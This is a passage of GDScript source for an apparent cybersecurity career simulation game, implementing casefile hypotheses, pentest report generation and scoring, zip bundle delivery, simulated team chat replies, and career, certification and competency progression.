			"integrity": integrity,
		})
	return out

func case_hypotheses() -> Array:
	return casefile_notes.duplicate(true)

func case_add_hypothesis(text: String) -> Dictionary:
	var clean := text.strip_edges()
	if clean == "":
		return {}
	if clean.length() > 160:
		clean = clean.substr(0, 160)
	_casefile_seq += 1
	var row := {
		"id": "H-%02d" % _casefile_seq,
		"text": clean,
		"status": "Open",
		"evidence": [],
		"when": sim_clock_text(),
		"by": session_user(),
	}
	casefile_notes.push_front(row)
	while casefile_notes.size() > 40:
		casefile_notes.pop_back()
	return row

func case_set_hypothesis(id: String, next: String) -> bool:
	if not HYPOTHESIS_STATES.has(next):
		return false
	for raw in casefile_notes:
		var row: Dictionary = raw
		if String(row["id"]) != id:
			continue
		if String(row["status"]) == next:
			return false
		row["status"] = next
		row["when"] = sim_clock_text()
		return true
	return false

func case_link_evidence(id: String, evidence_id: String) -> bool:
	var exists := false
	for raw in evidence:
		if String((raw as Dictionary).get("id", "")) == evidence_id:
			exists = true
			break
	if not exists:
		return false
	for raw in casefile_notes:
		var row: Dictionary = raw
		if String(row["id"]) != id:
			continue
		var linked: Array = row["evidence"]
		if linked.has(evidence_id):
			return false
		linked.append(evidence_id)
		return true
	return false

func case_latest_evidence_id() -> String:
	if evidence.is_empty():
		return ""
	return String((evidence[evidence.size() - 1] as Dictionary).get("id", ""))

# --- Report review -------------------------------------------------------
# Submission used to prove only that the boxes were ticked. The review reads
# the delivered work and returns a score, so the last step of the engagement
# teaches something instead of just closing a task.
func _review_check(id: String, label: String, ok: bool, detail: String, weight: int) -> Dictionary:
	return {"id": id, "label": label, "ok": ok, "detail": detail, "weight": weight}

func report_review() -> Dictionary:
	_build_mission()
	var checks: Array = []
	var evidence_count := evidence.size()
	checks.append(_review_check("evidence", "At least %d evidence items" % REPORT_EVIDENCE_TARGET, evidence_count >= REPORT_EVIDENCE_TARGET, "%d collected" % evidence_count, 20))
	var kinds := evidence_counts()
	var kind_count := 0
	for key in kinds.keys():
		if String(key) != "total" and int(kinds[key]) > 0:
			kind_count += 1
	checks.append(_review_check("kinds", "Evidence from three or more tools", kind_count >= 3, "%d kinds" % kind_count, 15))
	var sources := {}
	for raw in evidence:
		sources[String((raw as Dictionary).get("source", ""))] = true
	checks.append(_review_check("sources", "Evidence from three or more sources", sources.size() >= 3, "%d sources" % sources.size(), 10))
	var reviewed := reviewed_vulns.size()
	checks.append(_review_check("reviewed", "Every finding reviewed", vulnerabilities.size() > 0 and reviewed >= vulnerabilities.size(), "%d of %d" % [reviewed, vulnerabilities.size()], 15))
	var open := 0
	for raw in tasks:
		if String((raw as Dictionary)["status"]) != "Completed":
			open += 1
	checks.append(_review_check("tasks", "Every task closed", open == 0, "%d open" % open, 15))
	var case_done := case_complete()
	checks.append(_review_check("case", "The case is correlated across four tools", case_done, "%d of %d steps" % [int(case_progress()["done"]), int(case_progress()["total"])], 10))
	var document := String(resolve(report_path()).get("content", ""))
	checks.append(_review_check("document", "The report document is written", document.length() > 400, "%d characters" % document.length(), 15))
	var score := 0
	var gaps: Array = []
	for raw in checks:
		var check: Dictionary = raw
		if bool(check["ok"]):
			score += int(check["weight"])
		else:
			gaps.append(String(check["label"]))
	var grade := "Weak"
	if score >= 90:
		grade = "Excellent"
	elif score >= 75:
		grade = "Strong"
	elif score >= 55:
		grade = "Adequate"
	return {"score": score, "grade": grade, "checks": checks, "gaps": gaps, "at": sim_long_stamp()}

func report_review_saved() -> Dictionary:
	return _report_review.duplicate(true)

# --- Next day ------------------------------------------------------------
# The shift ends at 17:00 and the day only advances when the player asks for
# it. A delivered engagement closes; the next day opens the other pack on the
# same machine, with the same rules.
func begin_next_day() -> bool:
	if not shift_over():
		return false
	shift_day += 1
	shift_minutes = 0.0
	_shift_accum = 0.0
	_shift_warned = false
	if engagement_won():
		# The next engagement follows the player's career track, so a SOC
		# analyst is not handed another pentest report.
		var next := EngagementCatalog.pack_for_track(String(career.get("path", "pentest")), engagement_id)
		if next != "" and next != engagement_id:
			engagement_id = next
			engagement_seed = absi(engagement_seed) + 1
			_rebuild_engagement()
	save_game()
	return true

func _rebuild_engagement() -> void:
	_company_ready = false
	_mission_ready = false
	evidence = []
	objectives = {}
	reviewed_vulns = {}
	_report_submitted = false
	_report_bundle = ""
	_report_review = {}
	_evidence_seq = 0
	tasks = []
	mission = {}
	# The next pack brings its own topology and rules, so the old ones must not
	# survive the hand-over.
	_pack_data = {}
	_pack_data_id = ""
	net_subnets = []
	hosts = []
	alerts = []
	vulnerabilities = []
	packet_capture = []
	_build_mission()

func report_requirements() -> Dictionary:
	_build_mission()
	return {
		"evidence": evidence.size(),
		"evidence_needed": REPORT_EVIDENCE_TARGET,
		"reviewed": reviewed_vulns.size(),
		"findings": vulnerabilities.size(),
		"summary": objective_done("t7", 0),
		"findings_done": objective_done("t7", 1),
		"submitted": _report_submitted,
	}

func report_path() -> String:
	return client_folder() + "/report.md"

func report_bundle() -> String:
	return _report_bundle

func report_document_text() -> String:
	_build_mission()
	var t := sim_datetime()
	var today := "%04d-%02d-%02d" % [int(t["year"]), int(t["month"]), int(t["day"])]
	var summary_done := objective_done("t7", 0)
	var findings_done := objective_done("t7", 1)
	var status := "Draft"
	if _report_submitted:
		status = "Submitted"
	elif summary_done and findings_done:
		status = "Final"
	var lines: Array = []
	lines.append("# " + String(mission["title"]))
	lines.append("")
	lines.append("VANTA Security · Engagement " + String(mission["id"]))
	lines.append("")
	lines.append("- Client: " + String(mission["client"]))
	lines.append("- Client lead: " + String(mission["lead"]))
	lines.append("- Prepared by: " + user_name + " · " + user_role)
	lines.append("- Prepared on: " + today)
	lines.append("- Status: " + status)
	lines.append("- Workstation: " + machine_name)
	lines.append("")
	lines.append("## 1. Scope")
	lines.append("")
	lines.append(String(mission["brief"]))
	lines.append("")
	lines.append("Hosts in scope: " + _report_scope_hosts())
	lines.append("")
	lines.append("## 2. Executive summary")
	lines.append("")
	if summary_done:
		lines.append("The external assessment of " + String(mission["client"]) + " found " + str(vulnerabilities.size()) + " issues across the tested hosts. " + _report_severity_text())
	else:
		lines.append("Pending — not yet written.")
	lines.append("")
	lines.append("## 3. Findings")
	lines.append("")
	lines.append("| ID | Severity | CVSS | Host | Port | Finding | Reviewed |")
	lines.append("| --- | --- | --- | --- | --- | --- | --- |")
	for vuln in vulnerabilities:
		lines.append("| " + String(vuln["id"]) + " | " + String(vuln["severity"]) + " | " + String(vuln["cvss"]) + " | " + String(vuln["host"]) + " | " + str(int(vuln["port"])) + " | " + String(vuln["title"]) + " | " + ("yes" if reviewed_vulns.has(String(vuln["id"])) else "no") + " |")
	if not findings_done:
		lines.append("")
		lines.append("Findings not yet documented in VulnScope.")
	lines.append("")
	lines.append("## 4. Evidence appendix")
	lines.append("")
	if evidence.is_empty():
		lines.append("No evidence collected yet.")
	else:
		for i in range(evidence.size()):
			var e: Dictionary = evidence[i]
			lines.append(str(i + 1) + ". [" + String(e["id"]) + "] " + String(e["title"]) + " — " + String(e["detail"]) + " (" + String(e["source"]) + ", " + String(e["when"]) + ")")
	lines.append("")
	lines.append("## 5. Objectives")
	lines.append("")
	for task in tasks:
		var list := objectives_for(String(task["id"]))
		if list.is_empty():
			continue
		lines.append("### " + String(task["title"]))
		for objective in list:
			lines.append("- [" + ("x" if bool(objective["done"]) else " ") + "] " + String(objective["text"]))
		lines.append("")
	lines.append("## 6. Sign-off")
	lines.append("")
	lines.append("- Analyst: " + user_name)
	lines.append("- Delivered to: " + String(mission["lead"]))
	if _report_bundle != "":
		lines.append("- Delivery bundle: " + _report_bundle)
	return "\n".join(PackedStringArray(lines)) + "\n"

func _report_scope_hosts() -> String:
	var seen: Array = []
	for vuln in vulnerabilities:
		var key := String(vuln["host"])
		if not seen.has(key):
			seen.append(key)
	if seen.is_empty():
		return "none recorded"
	return ", ".join(PackedStringArray(seen))

func _report_severity_text() -> String:
	var counts := {}
	for vuln in vulnerabilities:
		var key := String(vuln["severity"])
		counts[key] = int(counts.get(key, 0)) + 1
	var parts: Array = []
	for key in ["Critical", "High", "Medium", "Low"]:
		if int(counts.get(key, 0)) > 0:
			parts.append(str(int(counts[key])) + " " + key.to_lower())
	return "Severity mix: " + (", ".join(PackedStringArray(parts)) if not parts.is_empty() else "none") + "."

func report_write_document() -> bool:
	_build_mission()
	var folder := client_folder()
	if resolve(folder).is_empty():
		if resolve("/Documents/Clients").is_empty():
			make_folder("/Documents", "Clients")
		make_folder("/Documents/Clients", client_folder_name())
	if resolve(folder).is_empty():
		return false
	return write_file(report_path(), report_document_text())

func _report_appendix_text() -> String:
	var lines: Array = ["# Evidence appendix", "", "Engagement " + String(mission["id"]) + " · " + String(mission["client"]), ""]
	if evidence.is_empty():
		lines.append("No evidence collected yet.")
	for i in range(evidence.size()):
		var e: Dictionary = evidence[i]
		lines.append(str(i + 1) + ". [" + String(e["id"]) + "] " + String(e["title"]) + " — " + String(e["detail"]) + " (" + String(e["kind"]) + ", " + String(e["source"]) + ", " + String(e["when"]) + ")")
	return "\n".join(PackedStringArray(lines)) + "\n"

func _report_manifest_text() -> String:
	var data := {
		"engagement": String(mission["id"]),
		"client": String(mission["client"]),
		"lead": String(mission["lead"]),
		"prepared_by": user_name,
		"status": "submitted" if _report_submitted else "draft",
		"generated": sim_long_stamp(),
		"findings": vulnerabilities.size(),
		"reviewed": reviewed_vulns.size(),
		"evidence": evidence.size(),
		"files": ["report.md", "evidence/appendix.md", "manifest.json"],
	}
	return JSON.stringify(data, "  ") + "\n"

func report_deliver_bundle() -> String:
	_build_mission()
	report_write_document()
	DirAccess.make_dir_recursive_absolute(ARCHIVE_DIR)
	var base := String(mission["id"]) + "-assessment-bundle"
	var file_name := base + ".zip"
	var suffix := 1
	while FileAccess.file_exists(ARCHIVE_DIR.path_join(file_name)):
		suffix += 1
		file_name = base + "-" + str(suffix) + ".zip"
	var pack := ZIPPacker.new()
	if pack.open(ARCHIVE_DIR.path_join(file_name)) != OK:
		return ""
	pack.start_file("report.md")
	pack.write_file(report_document_text().to_utf8_buffer())
	pack.close_file()
	pack.start_file("evidence/appendix.md")
	pack.write_file(_report_appendix_text().to_utf8_buffer())
	pack.close_file()
	pack.start_file("manifest.json")
	pack.write_file(_report_manifest_text().to_utf8_buffer())
	pack.close_file()
	pack.close()
	return file_name

func report_export() -> bool:
	_build_mission()
	if evidence.size() < 6:
		notify("Collect at least 6 pieces of evidence before exporting the appendix (" + str(evidence.size()) + " so far).")
		return false
	if objective_done("t6", 2):
		notify("The evidence appendix has already been exported.")
		return true
	var counts := evidence_counts()
	var kinds := 0
	for key in counts.keys():
		if key != "total" and int(counts[key]) > 0:
			kinds += 1
	var folder := client_folder()
	if resolve(folder).is_empty():
		report_write_document()
	if not resolve(folder).is_empty():
		var evidence_folder := folder + "/evidence"
		if resolve(evidence_folder).is_empty():
			make_folder(folder, "evidence")
		if not resolve(evidence_folder).is_empty():
			write_file(evidence_folder + "/appendix.md", _report_appendix_text())
	_record("t6", 2, "report", "Evidence appendix", "Exported " + str(evidence.size()) + " items across " + str(kinds) + " categories.", "Report", "just now")
	notify("Evidence appendix exported.")
	evidence_changed.emit()
	return true

func report_write_summary() -> bool:
	_build_mission()
	if evidence.size() < REPORT_EVIDENCE_TARGET:
		notify("The executive summary needs at least " + str(REPORT_EVIDENCE_TARGET) + " pieces of evidence (" + str(evidence.size()) + " so far).")
		return false
	if objective_done("t7", 0):
		notify("The executive summary is already written.")
		return true
	_record("t7", 0, "report", "Executive summary", "Scope, approach and headline findings written for " + String(mission["client"]) + ".", "Report", "just now")
	notify("Executive summary written.")
	evidence_changed.emit()
	return true

func report_document_findings() -> bool:
	_build_mission()
	if reviewed_vulns.size() < vulnerabilities.size():
		notify("Review every finding in VulnScope first (" + str(reviewed_vulns.size()) + " of " + str(vulnerabilities.size()) + ").")
		return false
	if objective_done("t7", 1):
		notify("The findings are already documented.")
		return true
	_record("t7", 1, "report", "Finding write-up", "Documented " + str(vulnerabilities.size()) + " findings with impact and remediation.", "Report", "just now")
	notify("Findings documented.")
	evidence_changed.emit()
	return true

func report_submit() -> bool:
	_build_mission()
	if is_incident():
		notify("This engagement closes on containment, not on a report. Clear the queue, isolate the beacon host and remove the persistence.")
		return false
	if _report_submitted:
		notify("The report was already submitted.")
		return true
	if not objective_done("t7", 0) or not objective_done("t7", 1):
		notify("Write the executive summary and document the findings first.")
		return false
	for t in tasks:
		if String(t["id"]) != "t7" and String(t["status"]) != "Completed":
			notify("Still open: " + String(t["title"]) + ".")
			return false
	_report_submitted = true
	var bundle := report_deliver_bundle()
	if bundle == "":
		_report_submitted = false
		notify("The delivery bundle could not be written. The report was not submitted.")
		return false
	_record("t7", 2, "report", "Final report submitted", "Delivered the ACME assessment report to " + String(mission["lead"]) + ".", "Report", "just now")
	_report_bundle = bundle
	_report_review = report_review()
	report_write_document()
	var attachments: Array = []
	if bundle != "":
		attachments.append({"name": bundle, "path": "archive://" + bundle})
		_record("t7", -1, "bundle", "Delivery bundle", bundle + " · report.md, evidence/appendix.md and manifest.json", "Report", "just now")
	var bundle_line := ""
	if bundle != "":
		bundle_line = "The delivery bundle " + bundle + " carries the report, the evidence appendix and the manifest.\n\n"
	mail.append({"id": "m7", "from": String(mission["lead"]), "address": "priya.nair@vanta.security", "subject": "ACME assessment delivered — thank you", "when": "now", "unread": true, "body": "Alex,\n\nThe ACME report landed and the client lead has it. " + bundle_line + "Clean write-up, and the evidence trail is exactly what we needed.\n\nTake the rest of the day, then I will line up the next engagement.\n\nPriya", "attachments": attachments})
	var bundle_note := "" if bundle == "" else " The delivery bundle is " + bundle + "."
	announcements.insert(0, {"title": "ACME assessment delivered", "author": String(mission["lead"]), "when": "just now", "body": "The ACME external network assessment has been submitted with " + str(evidence.size()) + " pieces of evidence." + bundle_note + " Nice work."})
	performance["completed"] = int(performance["completed"]) + 1
	career["delivered"] = int(career.get("delivered", 0)) + 1
	career_reviews.insert(0, {"date": "just now", "title": "Engagement delivered · " + String(mission["id"]), "detail": "Submitted the " + String(mission["client"]) + " assessment report with " + str(evidence.size()) + " pieces of evidence."})
	notify("Report submitted to " + String(mission["lead"]) + ". Assignment complete.")
	evidence_changed.emit()
	career_changed.emit()
	return true

func unread_mail() -> int:
	_build_company()
	var count := 0
	for m in mail:
		if bool(m["unread"]):
			count += 1
	return count

func set_task_status(task_id: String, status: String) -> bool:
	_build_mission()
	for t in tasks:
		if String(t["id"]) == task_id:
			if String(t["status"]) == status:
				return true
			t["status"] = status
			save_if_changed()
			evidence_changed.emit()
			career_changed.emit()
			return true
	return false

func task_counts() -> Dictionary:
	_build_company()
	var out := {"Pending": 0, "In progress": 0, "Completed": 0}
	for t in tasks:
		var status := String(t["status"])
		out[status] = int(out.get(status, 0)) + 1
	return out

func task_progress() -> float:
	_build_company()
	if tasks.is_empty():
		return 0.0
	var done := 0
	for t in tasks:
		if String(t["status"]) == "Completed":
			done += 1
	return float(done) / float(tasks.size())

func chat_lines(channel: String) -> Array:
	_build_company()
	return chat_channels.get(channel, [])

func send_mail(to_address: String, subject: String, body: String) -> bool:
	_build_company()
	var clean := body.strip_edges()
	if clean == "" or to_address.strip_edges() == "":
		return false
	var taken := {}
	for m in mail:
		taken[String(m.get("id", ""))] = true
	var seq := 1
	var id := "m-sent-1"
	while taken.has(id):
		seq += 1
		id = "m-sent-" + str(seq)
	mail.push_front({
		"id": id,
		"from": user_name + " (you)",
		"address": email,
		"to": to_address.strip_edges(),
		"subject": subject.strip_edges() if subject.strip_edges() != "" else "(no subject)",
		"when": "now",
		"unread": false,
		"body": clean,
		"attachments": [],
	})
	save_if_changed()
	return true

# Colleagues answer what the player actually said. An address, a host name, a
# CVE or a scope question gets a reply built from the machine state, so the
# chat reads as a team instead of a canned acknowledgement.
func chat_reply(channel: String, text: String) -> Dictionary:
	var lower := text.to_lower()
	var ip := _first_match(text, "\\b\\d{1,3}(?:\\.\\d{1,3}){3}\\b")
	if ip != "":
		var host := host_by_ip(ip)
		if host.is_empty():
			return {"name": "Yuki Tanaka", "text": ip + " is not in our asset list. Send me the source you found it in and I will check the feed."}
		return {"name": "Marcus Bell", "text": "That is " + String(host["hostname"]) + " (" + String(host["role"]) + ", " + String(host["os"]) + "). " + str(open_ports(ip).size()) + " open services and " + str(_alerts_for(ip)) + " alert(s) on the record. Start with " + port_summary(ip) + "."}
	var cve := _first_match(text, "CVE-\\d{4}-\\d{4,7}")
	if cve != "":
		return {"name": "Yuki Tanaka", "text": cve.to_upper() + " is in the feed. Match it against the exposed versions before you write it up. I want the banner, not the score."}
	for raw in hosts:
		var h: Dictionary = raw
		var name := String(h["hostname"])
		if name.length() > 3 and lower.contains(name.to_lower()):
			return {"name": "Dana Okafor", "text": name + " has " + str(open_ports(String(h["ip"])).size()) + " open services and " + str(_alerts_for(String(h["ip"]))) + " alert(s). If you touch it, write down the time."}
	if lower.contains("scope"):
		return {"name": "Priya Nair", "text": "Scope is the signed list in the client folder. If it is not on that list, stop and ask me before you scan it."}
	if lower.contains("alert") or lower.contains("triage"):
		return {"name": "Dana Okafor", "text": str(open_incidents()) + " alert(s) are still open. Close with evidence, not with a status click."}
	if lower.contains("password") or lower.contains("hash"):
		return {"name": "Marcus Bell", "text": "Hash every artefact before you attach it, and keep recovered passwords out of the report body."}
	match channel:
		"acme-assessment":
			return {"name": "Priya Nair", "text": "Good. Keep it inside the agreed ranges and log anything unusual."}
		"soc-general":
			return {"name": "Dana Okafor", "text": "Thanks. I will pick that up when I am back on shift."}
		"engagement-review":
			return {"name": "Marcus Bell", "text": "Noted. Bring the evidence to the review and we will sign it off."}
		"random":
			return {"name": "Owen Grant", "text": "Bold words for someone who scheduled the 6am lab."}
	return {}

func _alerts_for(ip: String) -> int:
	var count := 0
	for a in alerts:
		if String(a["source"]) == ip or String(a["destination"]) == ip:
			count += 1
	return count

func _first_match(text: String, pattern: String) -> String:
	var regex := RegEx.create_from_string(pattern)
	var hit := regex.search(text)
	return "" if hit == null else hit.get_string(0)

func send_chat(channel: String, text: String, sender: String = "You") -> void:
	_build_company()
	var lines: Array = chat_channels.get(channel, [])
	lines.append({"from": sender, "when": "now", "text": text})
	chat_channels[channel] = lines
	# A warning in team chat is remediation too: it stops the simulated click.
	var lower := text.to_lower()
	if lower.contains("phish") or lower.contains("lure") or lower.contains("invoice"):
		campaign["handled"] = true
	chat_sent += 1
	chat_changed.emit(channel)
	career_changed.emit()

func file_count(path: String = "/") -> int:
	var node := resolve(path)
	if node.is_empty():
		return 0
	if node["type"] == "file":
		return 1
	var total := 0
	for child in node["children"].values():
		total += file_count(String(child["path"]))
	return total

# ---------------------------------------------------------------------------
# Career progression and simulated internet (P12)
# ---------------------------------------------------------------------------

const CAREER_START_DELIVERED := 12
const STUDY_CREDIT_TOTAL := 7

var career: Dictionary = {}
var career_paths: Array = []
var certifications: Array = []
var study_topics: Dictionary = {}
var career_reviews: Array = []
var web_sites: Array = []
var web_pages: Dictionary = {}
var chat_sent := 0

var _career_ready := false
var _web_ready := false
# The shared internet: a search index that joins a username, a paste and a
# company page, plus the browser history the forensics view reads.
var web_index: Array = []
var web_history: Array = []
var usb_history: Array = []
var deleted_files: Array = []
var _internet_ready := false

func _build_career() -> void:
	if _career_ready:
		return
	_career_ready = true
	_build_mission()
	career_paths = [
		{"id": "pentest", "name": "Penetration Testing", "team": "Offensive Security", "icon": "bug", "tint": Color("#ff9f6e"), "summary": "Assess client systems, validate weaknesses and turn them into evidence a client can act on.",
			"ladder": ["Junior Penetration Tester", "Penetration Tester", "Senior Penetration Tester", "Lead Penetration Tester", "Principal Consultant"]},
		{"id": "redteam", "name": "Red Team Operations", "team": "Red Team", "icon": "activity", "tint": Color("#ff6b6b"), "summary": "Emulate adversaries inside authorised environments and measure what the defenders actually catch.",
			"ladder": ["Red Team Operator", "Red Team Specialist", "Senior Red Team Operator", "Red Team Lead", "Principal Adversary"]},
		{"id": "blue", "name": "Security Operations", "team": "Security Operations", "icon": "shield", "tint": Color("#8b9dff"), "summary": "Triage alerts, investigate real activity and keep the SOC queue honest through the night.",
			"ladder": ["SOC Analyst · Tier 1", "SOC Analyst · Tier 2", "Senior SOC Analyst", "SOC Shift Lead", "Detection Engineer"]},
		{"id": "threat", "name": "Threat Hunting", "team": "Threat Intelligence", "icon": "search", "tint": Color("#b197fc"), "summary": "Hunt for the activity the alerts never fired on and chart how an adversary really operates.",
			"ladder": ["Threat Intelligence Analyst", "Threat Hunter", "Senior Threat Hunter", "Hunt Team Lead", "Principal Threat Hunter"]},
	]
	career = {
		"path": "pentest",
		"rank": 1,
		"salary": 78000,
		"delivered": CAREER_START_DELIVERED,
		"breaches": 0,
		"started": "2024-03-04",
		"badge": "VSA-0421",
		"unlocks": ["Standard assessment toolkit", "Client evidence repository"],
	}
	certifications = [
		{"id": "CPT", "short": "CPT", "name": "VANTA Certified Penetration Tester", "topics": ["scope", "methodology"], "min_evidence": 10, "min_reviewed": 3, "earned": "",
			"note": "Core delivery certification for assessment work."},
		{"id": "CRT", "short": "CRT", "name": "VANTA Certified Red Team Operator", "topics": ["adversary", "reporting"], "min_evidence": 10, "min_reviewed": 4, "earned": "",
			"note": "Required for adversary emulation engagements."},
		{"id": "CSA", "short": "CSA", "name": "VANTA Certified SOC Analyst", "topics": ["triage", "logs"], "min_evidence": 6, "min_reviewed": 3, "earned": "",
			"note": "Detection and triage certification for the operations track."},
		{"id": "THP", "short": "THP", "name": "VANTA Threat Hunter Practitioner", "topics": ["threat-intel", "logs"], "min_evidence": 8, "min_reviewed": 4, "earned": "",
			"note": "Hunting certification built around indicators and log correlation."},
		{"id": "CWA", "short": "CWA", "name": "VANTA Web Application Tester", "topics": ["web", "methodology"], "min_evidence": 9, "min_reviewed": 3, "earned": "",
			"note": "Web assessment certification for exposed application tiers."},
		{"id": "CSP", "short": "CSP", "name": "VANTA Cloud Security Practitioner", "topics": ["cloud", "scope"], "min_evidence": 9, "min_reviewed": 3, "earned": "",
			"note": "Cloud and build pipeline security for delivery work."},
	]
	study_topics = {
		"scope": {"title": "Engagement scoping and authorisation", "area": "Delivery", "studied": false, "when": ""},
		"methodology": {"title": "Assessment methodology", "area": "Delivery", "studied": false, "when": ""},
		"reporting": {"title": "Writing findings clients act on", "area": "Reporting", "studied": false, "when": ""},
		"triage": {"title": "Alert triage workflow", "area": "Operations", "studied": false, "when": ""},
		"adversary": {"title": "Adversary emulation basics", "area": "Red team", "studied": false, "when": ""},
		"logs": {"title": "Evidence and log analysis", "area": "Operations", "studied": false, "when": ""},
		"threat-intel": {"title": "Threat intelligence indicators", "area": "Intelligence", "studied": false, "when": ""},
		"web": {"title": "Assessing exposed application tiers", "area": "Delivery", "studied": false, "when": ""},
		"cloud": {"title": "Build pipelines and credential scope", "area": "Delivery", "studied": false, "when": ""},
	}
	career_reviews = [
		{"date": "2026-09-12", "title": "Q3 performance review", "detail": "Exceeds expectations. Strong evidence handling and clear documentation."},
		{"date": "2026-06-30", "title": "Compensation review", "detail": "Salary adjusted to $78,000 with the move into the assessment team."},
	]
	user_role = career_title()

func career_path() -> Dictionary:
	_build_career()
	for p in career_paths:
		if String(p["id"]) == String(career["path"]):
			return p
	return {}

func career_title() -> String:
	_build_career()
	var path := career_path()
	if path.is_empty():
		return user_role
	var ladder: Array = path["ladder"]
	var idx: int = clampi(int(career["rank"]), 0, ladder.size() - 1)
	return String(ladder[idx])

func career_salary_text() -> String:
	_build_career()
	var digits := str(int(career["salary"]))
	var out := ""
	var placed := 0
	for i in range(digits.length() - 1, -1, -1):
		out = digits[i] + out
		placed += 1
		if placed % 3 == 0 and i > 0:
			out = "," + out
	return "$" + out

func career_reputation() -> Dictionary:
	_build_career()
	var counts := evidence_counts()
	var kinds := 0
	for key in ["file", "log", "hash", "finding", "packet", "notes", "report"]:
		if int(counts.get(key, 0)) > 0:
			kinds += 1
	var technical := clampf(float(int(counts["total"])) * 4.5 + float(reviewed_vulns.size()) * 5.0 + float(kinds) * 2.0, 0.0, 100.0)
	var investigation := clampf(mission_progress() * 100.0, 0.0, 100.0)
	var accuracy := 0.0
	if not vulnerabilities.is_empty():
		accuracy = clampf(float(reviewed_vulns.size()) / float(vulnerabilities.size()) * 100.0, 0.0, 100.0)
	var reporting := 0.0
	var steps := [["t6", 2], ["t7", 0], ["t7", 1], ["t7", 2]]
	for step in steps:
		if objective_done(String(step[0]), int(step[1])):
			reporting += 25.0
	var communication := 30.0 + task_progress() * 35.0 + float(mini(chat_sent, 5)) * 3.0
	if _report_submitted:
		communication += 15.0
	communication = clampf(communication, 0.0, 100.0)
	var scope := clampf(100.0 - float(int(career.get("breaches", 0))) * 25.0, 0.0, 100.0)
	return {
		"technical": int(round(technical)),
		"investigation": int(round(investigation)),
		"accuracy": int(round(accuracy)),
		"reporting": int(round(reporting)),
		"communication": int(round(communication)),
		"scope": int(round(scope)),
	}

# --- Competency profile ---------------------------------------------------
# The profile is a reading of the same state everything else uses: evidence
# collected, findings reviewed, alerts correlated and lessons finished. It adds
# a vocabulary for what the player can do, not a second progression track.
const COMPETENCY_DEFS := [
	{"id": "recon", "label": "Reconnaissance", "hint": "Discovery, OSINT and service enumeration"},
	{"id": "assessment", "label": "Vulnerability assessment", "hint": "Validated findings, not just scan output"},
	{"id": "detection", "label": "Detection and triage", "hint": "Alerts, logs and correlation"},
	{"id": "response", "label": "Incident response", "hint": "Containment, accounts and remote work"},
	{"id": "reporting", "label": "Reporting", "hint": "Evidence and documents a client can act on"},
	{"id": "operations", "label": "Service operations", "hint": "Tasks, delivery and shift discipline"},
]

# Each track leans on different competencies. A transfer is still allowed; the
# fit number simply tells the player what the move will feel like.
const ROLE_COMPETENCIES := {
	"pentest": {"recon": 0.25, "assessment": 0.3, "reporting": 0.25, "operations": 0.2},
	"redteam": {"recon": 0.3, "assessment": 0.2, "detection": 0.2, "response": 0.15, "reporting": 0.15},
	"blue": {"detection": 0.35, "response": 0.3, "reporting": 0.15, "operations": 0.2},
	"threat": {"detection": 0.3, "recon": 0.25, "assessment": 0.2, "reporting": 0.25},
}

func competency_profile() -> Array:
	_build_career()
	var counts := evidence_counts()
	var out: Array = []
	for raw in COMPETENCY_DEFS:
		var entry: Dictionary = raw
		var id := String(entry["id"])
		out.append({
			"id": id,
			"label": String(entry["label"]),
			"hint": String(entry["hint"]),
			"value": _competency_value(id, counts),
		})
	return out

func _competency_value(id: String, counts: Dictionary) -> int:
	var score := 0.0
	match id:
		"recon":
			if app_was_opened("netscan"):
				score += 30.0
			if app_was_opened("browser"):
				score += 10.0
			score += float(int(counts.get("file", 0))) * 4.0
			score += float(int(objective_progress("t3")["done"])) * 10.0
		"assessment":
			var total := vulnerabilities.size()
			if total > 0:
				score += float(reviewed_vulns.size()) / float(total) * 60.0
			if app_was_opened("vulnscan"):
				score += 15.0
			if app_was_opened("packets"):
				score += 10.0
			score += float(int(counts.get("finding", 0))) * 5.0
		"detection":
			score += float(mini(correlation_incidents().size(), 3)) * 15.0
			if app_was_opened("soc"):
				score += 20.0
			if app_was_opened("logs"):
				score += 15.0
			score += float(int(counts.get("log", 0))) * 6.0
		"response":
			if app_was_opened("compmgmt"):
				score += 20.0
			if app_was_opened("rdp"):
				score += 15.0
			if denial_count > 0:
				score += 10.0
			if endpoint_updating:
				score += 5.0
			score += float(int(learning_overall()["lessons_done"])) * 8.0
		"reporting":
			score += float(int(career_reputation()["reporting"])) * 0.6
			score += float(int(counts.get("report", 0))) * 8.0
			if _report_submitted:
				score += 20.0
		"operations":
			score += task_progress() * 45.0
			score += float(mini(chat_sent, 5)) * 4.0
			score += float(mini(shift_day - 1, 3)) * 8.0
			score += float(mini(completed_jobs(), 4)) * 4.0
	return clampi(int(round(score)), 0, 100)

func completed_jobs() -> int:
	var count := 0
	for job in jobs:
		if bool((job as Dictionary).get("done", false)):
			count += 1
	return count

func role_fit(path_id: String) -> int:
	var weights: Dictionary = ROLE_COMPETENCIES.get(path_id, {})
	if weights.is_empty():
		return 0
	var score := 0.0
	for raw in competency_profile():
		var entry: Dictionary = raw
		score += float(int(entry["value"])) * float(weights.get(String(entry["id"]), 0.0))
	return clampi(int(round(score)), 0, 100)

func strongest_competency() -> Dictionary:
	var best: Dictionary = {}
	for raw in competency_profile():
		var entry: Dictionary = raw
		if best.is_empty() or int(entry["value"]) > int(best["value"]):
			best = entry
	return best

func career_score() -> int:
	var r := career_reputation()
	var total := float(int(r["technical"])) * 0.25 + float(int(r["investigation"])) * 0.2 + float(int(r["accuracy"])) * 0.15 + float(int(r["reporting"])) * 0.2 + float(int(r["communication"])) * 0.1 + float(int(r["scope"])) * 0.1
	return int(round(total))

func career_requirements() -> Array:
	_build_career()
	var ladder: Array = career_path()["ladder"]
	var rank := int(career["rank"])
	var out: Array = []
	if rank >= ladder.size() - 1:
		return out
	var min_score := 60 if rank <= 1 else 70
	out.append({"text": "Close the current engagement", "met": engagement_won()})
	out.append({"text": "Earn at least 1 certification", "met": certification_count() >= 1})
	out.append({"text": "Career score of " + str(min_score) + " or higher (" + str(career_score()) + ")", "met": career_score() >= min_score})
	out.append({"text": "Review at least 3 findings", "met": reviewed_vulns.size() >= 3})
	if rank >= 2:
		out.append({"text": "Deliver 2 more assessments", "met": int(career["delivered"]) >= CAREER_START_DELIVERED + 2})
	if rank >= 3:
		out.append({"text": "Lead an engagement review", "met": false})
	return out

func can_promote() -> bool:
	var reqs := career_requirements()
	if reqs.is_empty():
		return false
	for r in reqs:
		if not bool(r["met"]):
			return false
	return true

func promote() -> bool:
	_build_career()
	var ladder: Array = career_path()["ladder"]
	var rank := int(career["rank"])
	if rank >= ladder.size() - 1:
		notify("You are already at the top of the " + String(career_path()["name"]) + " ladder.")
		return false
	if not can_promote():
		notify("The promotion review is not ready. Clear the remaining requirements first.")
		return false
